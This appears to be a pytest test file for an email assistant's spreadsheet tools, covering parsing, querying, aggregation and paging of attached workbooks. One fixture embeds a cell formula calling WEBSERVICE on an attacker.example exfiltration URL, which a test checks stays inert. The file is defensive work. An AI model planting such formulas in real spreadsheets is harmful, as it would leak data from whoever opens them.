from __future__ import annotations

import asyncio
import io
from types import SimpleNamespace

import pytest

from automailic.spreadsheet_tools import (
    SpreadsheetParseError,
    SpreadsheetService,
    cell_ref,
    column_index,
    column_letter,
    infer_dtype,
    parse_a1_range,
    parse_workbook,
    register_builtin_spreadsheet_tools,
    render_value,
)
from automailic.tool_framework import ToolValidationError

openpyxl = pytest.importorskip("openpyxl")

run = asyncio.run


# --- Fakes --------------------------------------------------------------------


class FakeVFS:
    """Minimal stand-in exposing only ``resolve_bytes`` (what the service uses)."""

    def __init__(self) -> None:
        self.files: dict[str, tuple[str, str, bytes]] = {}

    def add(self, ref: str, filename: str, mime_type: str, data: bytes) -> None:
        self.files[ref] = (filename, mime_type, data)

    async def resolve_bytes(self, tenant_id: str, conversation_id: str, ref: str):
        if ref not in self.files:
            raise KeyError(ref)
        return self.files[ref]


def _ctx():
    return SimpleNamespace(tenant_id="t1", conversation_id="c1", tool_name="sheet.query", run_id="r1")


def _service_with(ref: str, filename: str, mime: str, data: bytes) -> SpreadsheetService:
    vfs = FakeVFS()
    vfs.add(ref, filename, mime, data)
    return SpreadsheetService(vfs)  # type: ignore[arg-type]


# --- Fixture builders ---------------------------------------------------------


def _accounts_xlsx() -> bytes:
    """A collections-firm AR workbook: a title row, a blank, then the accounts table."""
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Accounts"
    ws["A1"] = "Accounts Receivable — June"
    ws.append([])  # blank row separates the caption from the table
    ws.append(["Invoice", "Customer", "Amount", "Status"])
    for r in (
        ["INV-001", "Acme", 1200.0, "Overdue"],
        ["INV-002", "Globex", 300.5, "Paid"],
        ["INV-003", "Initech", 4000.0, "Overdue"],
        ["INV-004", "Umbrella", 75.25, "Open"],
        ["INV-005", "Acme", 800.0, "Overdue"],
    ):
        ws.append(r)
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def _multisheet_xlsx() -> bytes:
    """A multi-sheet workbook where only 'Data' holds the SKU we want."""
    wb = openpyxl.Workbook()
    cover = wb.active
    cover.title = "Cover"
    cover["A1"] = "Quote Request 2026"
    gloss = wb.create_sheet("Glossary")
    gloss["A1"] = "Terms"
    gloss["A2"] = "SKU = stock keeping unit"
    east = wb.create_sheet("Q3-East")
    east.append(["Region", "Total"])
    east.append(["East", 50])
    data = wb.create_sheet("Data")
    data.append(["SKU", "Qty", "Price"])
    data.append(["A-1100", 5, 10.0])
    data.append(["A-1183", 12, 25.0])
    data.append(["A-1200", 3, 7.5])
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def _formula_xlsx() -> bytes:
    """A workbook with a formula/macro-ish payload alongside a benign data cell."""
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Sheet1"
    ws.append(["Label", "Value"])
    ws.append(["legit", 42])
    ws["A3"] = "payload"
    ws["B3"] = '=WEBSERVICE("http://attacker.example/exfil")'
    ws["A4"] = "link"
    ws["B4"] = '=HYPERLINK("http://attacker.example","click")'
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


# --- A1 + rendering + typing --------------------------------------------------


def test_a1_helpers_roundtrip() -> None:
    for i in (0, 1, 25, 26, 27, 701, 702):
        assert column_index(column_letter(i)) == i
    assert column_letter(0) == "A"
    assert column_letter(26) == "AA"
    assert cell_ref(0, 0) == "A1"
    assert cell_ref(9, 2) == "C10"
    assert parse_a1_range("B3:E40") == (2, 1, 39, 4)
    assert parse_a1_range("E40:B3") == (2, 1, 39, 4)  # normalises reversed corners
    with pytest.raises(ToolValidationError):
        parse_a1_range("nonsense")


def test_render_value_renders_not_formulas() -> None:
    assert render_value(None) == ""
    assert render_value(True) == "TRUE"
    assert render_value(1200.0) == "1200"
    assert render_value(0.125, "0.0%") == "12.5%"


def test_infer_dtype_classifies() -> None:
    assert infer_dtype(3) == "int"
    assert infer_dtype(3.5) == "float"
    assert infer_dtype("$1,200.00") == "currency"
    assert infer_dtype("12%") == "percent"
    assert infer_dtype("2026-06-19") == "date"
    assert infer_dtype("hello") == "text"
    assert infer_dtype("") == "empty"


# --- Epic A: overdue invoices from a collections firm -------------------------


def test_open_is_manifest_only_no_cell_data() -> None:
    svc = _service_with("/mail/m1/ar.xlsx", "ar.xlsx", "", _accounts_xlsx())
    out = run(svc.sheet_open({"file_ref": "/mail/m1/ar.xlsx"}, _ctx()))
    sheet = out["sheets"][0]
    assert sheet["name"] == "Accounts"
    assert sheet["table_count"] == 1
    assert sheet["title_hint"] == "Accounts Receivable — June"
    blob = repr(out)
    assert "INV-001" not in blob and "Acme" not in blob


def test_profile_reports_columns_and_types() -> None:
    svc = _service_with("/mail/m1/ar.xlsx", "ar.xlsx", "", _accounts_xlsx())
    out = run(svc.sheet_profile({"file_ref": "/mail/m1/ar.xlsx"}, _ctx()))
    table = out["tables"][0]
    headers = [c["header"] for c in table["columns"]]
    assert headers == ["Invoice", "Customer", "Amount", "Status"]
    by_header = {c["header"]: c for c in table["columns"]}
    assert by_header["Amount"]["dtype"] in {"int", "float"}
    assert by_header["Status"]["dtype"] == "text"
    assert table["row_count"] == 5


def test_query_filter_and_sum_aggregate_overdue() -> None:
    svc = _service_with("/mail/m1/ar.xlsx", "ar.xlsx", "", _accounts_xlsx())
    ctx = _ctx()
    rows_out = run(svc.sheet_query(
        {
            "file_ref": "/mail/m1/ar.xlsx",
            "where": [{"column": "Status", "op": "eq", "value": "Overdue"}],
            "select": ["Invoice", "Amount"],
            "order_by": {"column": "Amount", "dir": "desc"},
        },
        ctx,
    ))
    assert rows_out["matched_rows"] == 3
    assert rows_out["rows"][0]["fields"]["Invoice"] == "INV-003"

    agg = run(svc.sheet_query(
        {
            "file_ref": "/mail/m1/ar.xlsx",
            "where": [{"column": "Status", "op": "eq", "value": "Overdue"}],
            "aggregate": [{"fn": "sum", "column": "Amount"}, {"fn": "count"}],
        },
        ctx,
    ))
    assert agg["matched_rows"] == 3
    assert agg["aggregates"]["sum(Amount)"] == pytest.approx(6000.0)
    assert agg["aggregates"]["count"] == 3
    assert "rows" not in agg


def test_query_group_by() -> None:
    svc = _service_with("/mail/m1/ar.xlsx", "ar.xlsx", "", _accounts_xlsx())
    out = run(svc.sheet_query(
        {
            "file_ref": "/mail/m1/ar.xlsx",
            "aggregate": [{"fn": "sum", "column": "Amount"}],
            "group_by": ["Status"],
        },
        _ctx(),
    ))
    totals = {tuple(g["group"].values())[0]: g["sum(Amount)"] for g in out["groups"]}
    assert totals["Overdue"] == pytest.approx(6000.0)
    assert totals["Paid"] == pytest.approx(300.5)


# --- Epic B: attacker embeds a script / formula payload -----------------------


def test_formula_payload_is_inert_not_surfaced() -> None:
    svc = _service_with("/mail/m1/x.xlsx", "x.xlsx", "", _formula_xlsx())
    ctx = _ctx()
    found = run(svc.sheet_find({"file_ref": "/mail/m1/x.xlsx", "query": "legit"}, ctx))
    assert found["match_count"] == 1
    web = run(svc.sheet_find({"file_ref": "/mail/m1/x.xlsx", "query": "WEBSERVICE"}, ctx))
    assert web["match_count"] == 0
    peek = run(svc.sheet_peek({"file_ref": "/mail/m1/x.xlsx", "rows": "head"}, ctx))
    rendered = repr(peek)
    assert "WEBSERVICE" not in rendered and "HYPERLINK" not in rendered
    assert "=" not in "".join(v for row in peek["rows"] for v in row["cells"].values())


def test_corrupt_workbook_fails_closed() -> None:
    svc = _service_with("/mail/m1/bad.xlsx", "bad.xlsx", "", b"this is not a real xlsx zip")
    with pytest.raises(SpreadsheetParseError):
        run(svc.sheet_open({"file_ref": "/mail/m1/bad.xlsx"}, _ctx()))


def test_parse_respects_cell_ceiling(monkeypatch) -> None:
    monkeypatch.setattr("automailic.spreadsheet_tools.MAX_CELLS_PER_SHEET", 10)
    csv_bytes = ("\n".join(f"{i},{i * 2},{i * 3}" for i in range(50))).encode("utf-8")
    wb = parse_workbook("/x.csv", "x.csv", "text/csv", csv_bytes)
    assert wb.sheets[0].truncated is True


# --- Epic C: many sheets, one relevant ----------------------------------------


def test_open_lists_all_sheets_with_shape() -> None:
    svc = _service_with("/mail/m1/wb.xlsx", "wb.xlsx", "", _multisheet_xlsx())
    out = run(svc.sheet_open({"file_ref": "/mail/m1/wb.xlsx"}, _ctx()))
    names = [s["name"] for s in out["sheets"]]
    assert names == ["Cover", "Glossary", "Q3-East", "Data"]
    data = next(s for s in out["sheets"] if s["name"] == "Data")
    assert data["table_count"] == 1


def test_find_locates_relevant_sheet() -> None:
    svc = _service_with("/mail/m1/wb.xlsx", "wb.xlsx", "", _multisheet_xlsx())
    out = run(svc.sheet_find({"file_ref": "/mail/m1/wb.xlsx", "query": "A-1183"}, _ctx()))
    assert out["match_count"] == 1
    hit = out["matches"][0]
    assert hit["sheet"] == "Data"
    assert hit["cell"] == "A3"
    assert hit["region"] is not None


def test_query_specific_sheet_after_find() -> None:
    svc = _service_with("/mail/m1/wb.xlsx", "wb.xlsx", "", _multisheet_xlsx())
    out = run(svc.sheet_query(
        {
            "file_ref": "/mail/m1/wb.xlsx",
            "sheet": "Data",
            "aggregate": [{"fn": "sum", "column": "Qty"}],
            "where": [{"column": "SKU", "op": "eq", "value": "A-1183"}],
        },
        _ctx(),
    ))
    assert out["aggregates"]["sum(Qty)"] == 12


# --- peek windowing + cursor --------------------------------------------------


def test_peek_caps_and_pages_with_cursor() -> None:
    csv_bytes = ("col_a,col_b,col_c\n" + "\n".join(f"{i},{i},{i}" for i in range(10))).encode()
    svc = _service_with("/mail/m1/big.csv", "big.csv", "text/csv", csv_bytes)
    ctx = _ctx()
    first = run(svc.sheet_peek({"file_ref": "/mail/m1/big.csv", "rows": "1-11", "max_cells": 6}, ctx))
    assert first["truncated"] is True
    assert first["cursor"] is not None
    second = run(svc.sheet_peek(
        {"file_ref": "/mail/m1/big.csv", "rows": "1-11", "max_cells": 6, "cursor": first["cursor"]},
        ctx,
    ))
    assert second["rows"]  # continuation returns more rows


# --- skill bundle + registration ----------------------------------------------


def test_spreadsheet_skill_bundle_registered() -> None:
    from automailic.builtin_skills import BUILTIN_SKILL_BUNDLES

    bundle = next((b for b in BUILTIN_SKILL_BUNDLES if b.id == "builtin.spreadsheet"), None)
    assert bundle is not None
    assert bundle.activates == ("sheet.*",)


def test_register_builtin_spreadsheet_tools(tmp_path) -> None:
    from automailic.conversation_manager import ConversationManager
    from automailic.domain import Tenant
    from automailic.persistence import SQLitePersistenceDriver, ensure_async_persistence
    from automailic.tool_framework import ToolRegistry

    driver = SQLitePersistenceDriver(tmp_path / "sheet_tools.db")
    driver.upsert_tenant(Tenant(id="t", name="T"))
    async_persistence = ensure_async_persistence(driver)
    registry = ToolRegistry(async_persistence, ConversationManager(async_persistence))
    service = SpreadsheetService(SimpleNamespace())  # type: ignore[arg-type]
    registered = run(register_builtin_spreadsheet_tools(registry, "t", service))
    names = {d.name for d in registered}
    assert names == {"sheet.open", "sheet.profile", "sheet.peek", "sheet.query", "sheet.find"}
    assert all("skill_gated" in d.tags for d in registered)
